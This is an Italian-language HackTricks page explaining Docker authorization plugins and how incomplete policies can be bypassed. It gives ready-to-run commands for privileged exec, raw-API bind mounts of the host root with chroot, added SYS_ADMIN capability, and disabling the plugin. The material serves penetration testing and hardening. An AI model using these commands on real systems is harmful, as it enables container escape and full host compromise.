# <span class="translation-source-anchor" id="runtime-authorization-plugins"></span>Plugin di autorizzazione runtime

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

I plugin di autorizzazione runtime costituiscono un livello aggiuntivo di policy che determina se un chiamante può eseguire una determinata azione del daemon. Docker è l’esempio classico. Per impostazione predefinita, chiunque possa comunicare con il daemon Docker ne ha di fatto il controllo completo. I plugin di autorizzazione cercano di limitare questo modello esaminando l’utente autenticato e l’operazione API richiesta, quindi consentendo o negando la richiesta in base alla policy.

Questo argomento merita una pagina a sé perché modifica il modello di sfruttamento quando un utente malintenzionato ha già accesso a un’API Docker o a un utente appartenente al gruppo `docker`. In questi ambienti la domanda non è più soltanto «posso raggiungere il daemon?», ma anche «il daemon è protetto da un livello di autorizzazione e, in caso affermativo, è possibile aggirare tale livello tramite endpoint non gestiti, un parsing JSON debole o autorizzazioni per la gestione dei plugin?»

## <span class="translation-source-anchor" id="operation"></span>Operazione

Quando una richiesta raggiunge il daemon Docker, il sottosistema di autorizzazione può passare il contesto della richiesta a uno o più plugin installati. Il plugin vede l’identità dell’utente autenticato, i dettagli della richiesta, alcune intestazioni selezionate e parti del corpo della richiesta o della risposta quando il tipo di contenuto è compatibile. È possibile concatenare più plugin e l’accesso viene concesso solo se tutti consentono la richiesta.

Questo modello sembra solido, ma la sua sicurezza dipende interamente da quanto a fondo l’autore della policy ha compreso l’API. Un plugin che blocca `docker run --privileged` ma ignora `docker exec`, non rileva chiavi JSON alternative come `Binds` al livello superiore o consente l’amministrazione dei plugin può creare una falsa impressione di restrizione, lasciando comunque aperte vie dirette per l’escalation dei privilegi.

## <span class="translation-source-anchor" id="common-plugin-targets"></span>Obiettivi comuni dei plugin

Ecco le aree importanti da esaminare nella policy:

- endpoint per la creazione dei container
- campi di `HostConfig` come `Binds`, `Mounts`, `Privileged`, `CapAdd`, `PidMode` e le opzioni di condivisione degli spazi dei nomi
- comportamento di `docker exec`
- endpoint per la gestione dei plugin
- qualsiasi endpoint che possa attivare indirettamente azioni runtime al di fuori del modello di policy previsto

Storicamente, esempi come il plugin `authz` di Twistlock e plugin didattici semplici come `authobot` hanno reso questo modello facile da studiare, perché i relativi file di policy e percorsi del codice mostravano come veniva effettivamente implementata la mappatura tra endpoint e azioni. Per le attività di valutazione, la lezione importante è che l’autore della policy deve conoscere l’intera superficie API, non soltanto i comandi CLI più evidenti.

## <span class="translation-source-anchor" id="abuse"></span>Sfruttare

Il primo obiettivo è capire che cosa viene effettivamente bloccato. Se il daemon nega un’azione, il messaggio di errore spesso rivela il nome del plugin, aiutando a identificare il controllo in uso:

```bash
docker ps
docker run --rm -it --privileged ubuntu:24.04 bash
docker plugin ls
```

Se hai bisogno di un’analisi più approfondita degli endpoint, strumenti come `docker_auth_profiler` sono utili perché automatizzano l’attività altrimenti ripetitiva di verificare quali route API e strutture JSON siano effettivamente consentite dal plugin.

Se l’ambiente usa un plugin personalizzato e puoi interagire con l’API, individua quali campi degli oggetti vengono effettivamente filtrati:

```bash
docker version
docker inspect <container> 2>/dev/null | head
curl --unix-socket /var/run/docker.sock http:/version
curl --unix-socket /var/run/docker.sock http:/v1.41/containers/json
```

Questi controlli sono importanti perché molti errori di autorizzazione riguardano campi specifici, non concetti generali. Un plugin può rifiutare uno schema CLI senza bloccare del tutto la struttura API equivalente.

### <span class="translation-source-anchor" id="full-example-docker-exec-adds-privilege-after-container-creation"></span>Esempio completo: `docker exec` aggiunge privilegi dopo la creazione del container

Una policy che blocca la creazione di container privilegiati, ma consente la creazione di container senza restrizioni insieme a `docker exec`, può comunque essere aggirata:

```bash
docker run -d --security-opt seccomp=unconfined --security-opt apparmor=unconfined ubuntu:24.04 sleep infinity
docker ps
docker exec -it --privileged <container_id> bash
```

Se il daemon accetta il secondo passaggio, l’utente ha ripristinato un processo interattivo privilegiato all’interno di un container che l’autore della policy riteneva soggetto a restrizioni.

Una regola `sudo` limitata può esporre lo stesso percorso anche quando il chiamante non può accedere direttamente al socket Docker. Ad esempio, una concessione che consente di eseguire come root `/usr/bin/docker exec *` può permettere al chiamante di fornire le opzioni `--privileged` e `--user root` di Docker. È comunque necessario un container in esecuzione; su alcuni host Linux, il suo ID è visibile nella riga di comando di un processo `containerd-shim` quando `docker ps` è negato. Considera la regola un punto di partenza per la revisione: verifica la policy sudo effettiva, i controlli di autorizzazione del daemon, gli spazi dei nomi utente e se il processo risultante può raggiungere un dispositivo host o un mount host scrivibile. Docker documenta le opzioni di exec nel suo [riferimento della CLI](https://docs.docker.com/reference/cli/docker/container/exec/).

Un wrapper eseguito come root che accetta un file Compose scelto dal chiamante deve convalidare l’intero [modello di servizio Compose](https://docs.docker.com/reference/compose-file/services/), non limitarsi a rifiutare `privileged: true` e a richiedere `:ro` sui mount bind. Esamina `cap_add`, `security_opt`, i dispositivi, gli spazi dei nomi, gli input di build e ogni sintassi di volume supportata. A seconda delle policy del daemon e del kernel, un mount bind in sola lettura può comunque diventare scrivibile dall’interno di un container dotato delle capacità adeguate e di un confinamento di sicurezza permissivo. Vanno inoltre esaminate le allowlist dei percorsi host basate soltanto sul prefisso e i controlli dei collegamenti simbolici sull’ultimo componente del percorso. Una regola sudo e una chiamata letterale a `docker-compose up` individuano un possibile caso da approfondire; la possibilità di sfruttarlo dipende dalla convalida effettiva del wrapper e dalle restrizioni del daemon in esecuzione.

### <span class="translation-source-anchor" id="full-example-bind-mount-through-raw-api"></span>Esempio completo: mount bind tramite API grezza

Alcune policy difettose esaminano una sola struttura JSON. Se il mount bind del filesystem radice non viene bloccato in modo coerente, è comunque possibile montare l’host:

```bash
docker version
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","Binds":["/:/host"]}' \
  http:/v1.41/containers/create
docker start <container_id>
docker exec -it <container_id> chroot /host /bin/bash
```

La stessa idea può presentarsi anche sotto `HostConfig`:

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","HostConfig":{"Binds":["/:/host"]}}' \
  http:/v1.41/containers/create
```

L’impatto è la fuga completa dal filesystem host. L’aspetto interessante è che l’elusione deriva da una copertura incompleta della policy, non da un bug del kernel.

### <span class="translation-source-anchor" id="full-example-unchecked-capability-attribute"></span>Esempio completo: attributo di capacità non controllato

Se la policy dimentica di filtrare un attributo relativo alle capacità, l’aggressore potrebbe creare un container che riacquisisce una capacità pericolosa:

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"ubuntu:24.04","HostConfig":{"CapAdd":["SYS_ADMIN"]}}' \
  http:/v1.41/containers/create
docker start <container_id>
docker exec -it <container_id> bash
capsh --print
```

Una volta ottenuta `CAP_SYS_ADMIN` o una capacità altrettanto potente, diventano praticabili molte tecniche di evasione dal container descritte in [capabilities.md](protections/capabilities.md) e [privileged-containers.md](privileged-containers.md).

### <span class="translation-source-anchor" id="full-example-disabling-the-plugin"></span>Esempio completo: disabilitare il plugin

Se sono consentite le operazioni di gestione dei plugin, il modo più semplice per aggirare il controllo potrebbe essere disattivarlo del tutto:

```bash
docker plugin ls
docker plugin disable <plugin_name>
docker run --rm -it --privileged -v /:/host ubuntu:24.04 chroot /host /bin/bash
docker plugin enable <plugin_name>
```

Si tratta di un errore nelle policy a livello del control plane. Il livello di autorizzazione esiste, ma l’utente che avrebbe dovuto limitare conserva comunque il permesso di disattivarlo.

## <span class="translation-source-anchor" id="checks"></span>Verifiche

Questi comandi servono a individuare se esiste un livello di policy e se sembra completo o superficiale.

```bash
docker plugin ls
docker info 2>/dev/null | grep -i authorization
docker run --rm -it --privileged ubuntu:24.04 bash
curl --unix-socket /var/run/docker.sock http:/v1.41/plugins 2>/dev/null
```

Ecco cosa è interessante:

- I messaggi di diniego che includono il nome di un plugin confermano l’esistenza di un livello di autorizzazione e spesso ne rivelano l’implementazione esatta.
- Un elenco di plugin visibile all’attaccante potrebbe bastare per scoprire se è possibile disattivare o riconfigurare i plugin.
- Una policy che blocca solo le azioni CLI più ovvie, ma non le richieste API dirette, va considerata aggirabile finché non si dimostra il contrario.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Impostazioni predefinite del runtime

| Runtime / piattaforma | Stato predefinito | Comportamento predefinito | Indebolimenti manuali comuni |
| --- | --- | --- | --- |
| Docker Engine | Non abilitato per impostazione predefinita | L’accesso al daemon è, di fatto, tutto o niente, a meno che non sia configurato un plugin di autorizzazione | policy dei plugin incompleta, blacklist anziché allowlist, gestione dei plugin consentita, punti ciechi a livello di campo |
| Podman | Non esiste un equivalente diretto comune | Podman si basa in genere più sui permessi Unix, sull’esecuzione rootless e sulle scelte di esposizione delle API che sui plugin di autorizzazione in stile Docker | esposizione ampia di un’API Podman con privilegi root, permessi deboli sul socket |
| containerd / CRI-O | Modello di controllo diverso | Questi runtime si basano in genere sui permessi dei socket, sui confini di fiducia dei nodi e sui controlli degli orchestratori a livello superiore, anziché sui plugin di autorizzazione di Docker | montare il socket nei workload, presupposti di fiducia deboli a livello di nodo |
| Kubernetes | Usa authn/authz nei livelli dell’API server e del kubelet, non i plugin authz di Docker | RBAC del cluster e controlli di ammissione sono il principale livello di policy | RBAC troppo permissivo, policy di ammissione debole, esposizione diretta delle API del kubelet o del runtime |

{{#include ../../../banners/hacktricks-training.md}}
